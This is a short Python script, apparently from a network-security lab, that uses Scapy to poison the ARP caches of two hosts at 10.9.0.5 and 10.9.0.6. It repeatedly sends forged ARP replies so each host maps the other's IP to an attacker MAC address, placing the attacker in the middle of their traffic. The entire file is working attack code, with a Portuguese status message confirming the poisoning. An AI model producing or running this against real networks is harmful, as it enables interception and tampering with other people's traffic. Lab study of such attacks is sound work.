from scapy.all import *
import time

IP_A = "10.9.0.5"
MAC_A = "02:42:0a:09:00:05"
IP_B = "10.9.0.6"
MAC_B = "02:42:0a:09:00:06"
MAC_M = "02:42:0a:09:00:69"

pkt_to_A = Ether(dst=MAC_A, src=MAC_M) / ARP(
    op=2, hwsrc=MAC_M, psrc=IP_B, hwdst=MAC_A, pdst=IP_A
)

pkt_to_B = Ether(dst=MAC_B, src=MAC_M) / ARP(
    op=2, hwsrc=MAC_M, psrc=IP_A, hwdst=MAC_B, pdst=IP_B
)

while True:
    sendp(pkt_to_A, iface="eth0", verbose=False)
    sendp(pkt_to_B, iface="eth0", verbose=False)
    print("[+] ARP cache de A e B envenenado (B->M em A, A->M em B)")
    time.sleep(5)
